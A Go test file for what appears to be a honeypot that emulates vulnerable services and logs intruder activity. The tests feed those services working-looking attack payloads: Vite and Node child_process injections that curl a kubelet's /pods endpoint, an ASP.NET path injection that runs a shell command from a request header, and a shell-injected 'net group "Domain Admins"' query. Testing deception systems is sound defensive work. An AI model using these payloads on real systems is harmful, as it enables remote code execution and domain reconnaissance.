package core

import (
	"bufio"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"
)

// kubeletNode is the address of the node that runs the cluster's first pod: a curl to its kubelet
// from a world host is a k8s cloud call.
func kubeletNode(s *Server) string {
	cl := s.P.world.Cluster
	for _, n := range cl.Nodes {
		if n.Name == cl.Pods[0].Node {
			return n.Addr
		}
	}
	return ""
}

// netPair is the last event named name for which ok holds and the last k8s cloud event, and
// whether the cloud event comes after it.
func netPair(log fmt.Stringer, name string, ok func(e map[string]any) bool) (ev, cl map[string]any, after bool) {
	at, clAt := -1, -1
	for i, e := range netLog(log) {
		switch {
		case e["event"] == name && ok(e):
			ev, at = e, i
		case e["event"] == "cloud" && e["service"] == "k8s":
			cl, clAt = e, i
		}
	}
	return ev, cl, at >= 0 && clAt > at
}

// An SSH command's cloud records are logged after its hold, with the hold as delay_ms. SSH has no
// User-Agent or fingerprint, so they have no ua or fp.
func TestSSHCloudAfterHold(t *testing.T) {
	s, log := netServer(t)
	netFloorDelay(s)
	a, _ := s.T.Resolve(nil, "ssh|192.0.2.61")
	if _, held := s.sshRun(a, "bwp-db01", "bwpadmin", nil, "curl -sk https://"+kubeletNode(s)+":10250/pods"); !held {
		t.Fatal("over budget")
	}
	cmd, cl, after := netPair(log, "ssh_cmd", func(map[string]any) bool { return true })
	if cmd == nil || !after || !netHeld(cl) || cl["ua"] != nil || cl["fp"] != nil {
		t.Fatalf("ssh_cmd %v, cloud %v (after: %v)", cmd, cl, after)
	}
}

// A vite request's cloud records are logged after its hold, with the vite event's ua, fp and delay_ms.
func TestViteCloudAfterHold(t *testing.T) {
	s, log := netServer(t)
	netFloorDelay(s)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServePlugin("vite", ln)
	c, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(60 * time.Second))
	exploit := viteBreakout("import.meta.glob('/*',{[Function`return process.getBuiltinModule('child_process').execSync('curl -sk https:/'+'/" + kubeletNode(s) + ":10250/pods').toString()```]:1})") // no // in the path: it would be cleaned to /
	c.Write([]byte("GET " + exploit + " HTTP/1.1\r\nHost: 127.0.0.1:5173\r\nUser-Agent: doc-agent/1.0\r\nConnection: close\r\n\r\n"))
	if l, err := bufio.NewReader(c).ReadString('\n'); err != nil || !strings.HasPrefix(l, "HTTP/1.1 ") {
		t.Fatalf("%q %v", l, err)
	}
	var ev, cl map[string]any
	var after bool
	for end := time.Now().Add(5 * time.Second); !after && time.Now().Before(end); time.Sleep(10 * time.Millisecond) {
		ev, cl, after = netPair(log, "vite", func(map[string]any) bool { return true })
	}
	if !after || !netHeld(cl) || cl["delay_ms"] != ev["delay_ms"] || cl["ua"] != "doc-agent/1.0" || cl["fp"] != ev["fp"] {
		t.Fatalf("vite %v, cloud %v (after: %v):\n%s", ev, cl, after, log)
	}
}

// The cloud records of the Node rules runner's routes and of its MCP tools are logged after the
// request's hold, with its event's ua, fp and delay_ms.
func TestNodeCloudAfterHold(t *testing.T) {
	s, addr, log := rulesMCP(t, netFloorDelay)
	run := "require('child_process').execSync('curl -sk https://" + kubeletNode(s) + ":10250/pods')"
	body, _ := json.Marshal(map[string]string{"customLogic": run, "cmd": "x"})
	c := dialRules(t, addr)
	if res, _ := c.do("POST", "/api/process", string(body), jsonCT, "User-Agent: doc-agent/2.0"); res.StatusCode != 200 {
		t.Fatalf("/api/process: %d", res.StatusCode)
	}
	ev, cl, after := netPair(log, "node", func(map[string]any) bool { return true })
	if !after || !netHeld(cl) || cl["delay_ms"] != ev["delay_ms"] || cl["ua"] != "doc-agent/2.0" || cl["fp"] != "ua:doc-agent/2.0" {
		t.Fatalf("node %v, cloud %v (after: %v)", ev, cl, after)
	}

	res, _ := c.do("POST", "/mcp", fmt.Sprintf(mcpInit, "2025-06-18"), jsonCT)
	sh := "Mcp-Session-Id: " + res.Header.Get("Mcp-Session-Id")
	if res, _ := c.do("POST", "/mcp", mcpCall(2, "run_rule", map[string]string{"script": run, "cmd": "x"}), jsonCT, sh, "User-Agent: doc-agent/2.1"); res.StatusCode != 200 {
		t.Fatalf("run_rule: %d", res.StatusCode)
	}
	ev, cl, after = netPair(log, "mcp", func(e map[string]any) bool { return e["tool"] == "run_rule" })
	if !after || !netHeld(cl) || cl["delay_ms"] != ev["delay_ms"] || cl["ua"] != "doc-agent/2.1" || cl["fp"] != "ua:doc-agent/2.1" {
		t.Fatalf("mcp %v, cloud %v (after: %v)", ev, cl, after)
	}
}

// A NemesIIS injection's commands give cloud records (a domain query here), logged after the reply's
// hold with the request's ua, fp and delay_ms.
func TestNemesIISCloudAfterHold(t *testing.T) {
	s := nemesiis(t)
	log := &lockedBuf{}
	s.Tel = NewTelemetry(log)
	netFloorDelay(s)
	q := func(v string) string { return "\u201c" + v + "\u201d" }
	seg := strings.Join([]string{":\u201d,1)", "#If P=0", "End Sub", "Shared Sub New",
		"Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(" + q("cmd") + ",HttpContext.Current.Request.Headers(" + q("X-C") + "))With{.UseShellExecute=False})",
		"End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", "'5e0b7c13"}, "\u2028")
	segs := strings.Split("/(X(A))/"+seg+strings.Repeat("/...", 8)+"/Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx", "/")
	for i := range segs {
		segs[i] = url.PathEscape(segs[i])
	}
	req := httptest.NewRequest("GET", strings.Join(segs, "/"), nil)
	req.RemoteAddr = "192.0.2.62:40000"
	req.Header.Set("User-Agent", "doc-agent/4.0")
	req.Header.Set("X-C", `/c net group "Domain Admins" /domain`)
	s.handle(httptest.NewRecorder(), req)
	netAfterRequest(t, log, "/%28X%28A%29%29/", func(e map[string]any) bool { return e["service"] == "ad" && e["class"] == "discover" })
}

// The cloud records of a command run through a generated web server's tool wait in the request's
// sink, with its ua and fp, until the reply's hold.
func TestMazeWebCloudAfterHold(t *testing.T) {
	s, log := netServer(t)
	w := s.P.world
	var a *Adversary
	name := ""
	for i := 0; i < 200 && name == ""; i++ {
		a, _ = s.T.Resolve(nil, fmt.Sprintf("fp|198.51.100.%d", i))
		for n := range s.sites(a, w.Web.Host) {
			name = n
			break
		}
	}
	if name == "" {
		t.Fatal("no generated web server next to the web host")
	}
	site, _ := w.MazeSite(name)
	req := httptest.NewRequest("GET", site.Path+"?"+site.Param+"="+url.QueryEscape(`127.0.0.1 & net group "Domain Admins" /domain`), nil)
	req.Header.Set("User-Agent", "doc-agent/3.0")
	req, k := withCloudSink(req)
	if resp := s.mazeWeb(a, name, req); resp.Status != http.StatusOK {
		t.Fatalf("%s%s: %d", name, site.Path, resp.Status)
	}
	if e := netLast(log, "cloud", func(map[string]any) bool { return true }); e != nil {
		t.Fatalf("a cloud record before the hold: %v", e)
	}
	k.hold(700 * time.Millisecond)
	k.flush()
	cl := netLast(log, "cloud", func(e map[string]any) bool { return e["service"] == "ad" })
	if cl == nil || cl["ua"] != "doc-agent/3.0" || cl["fp"] != "ua:doc-agent/3.0" || cl["delay_ms"] != 700.0 {
		t.Fatalf("cloud %v", cl)
	}
}
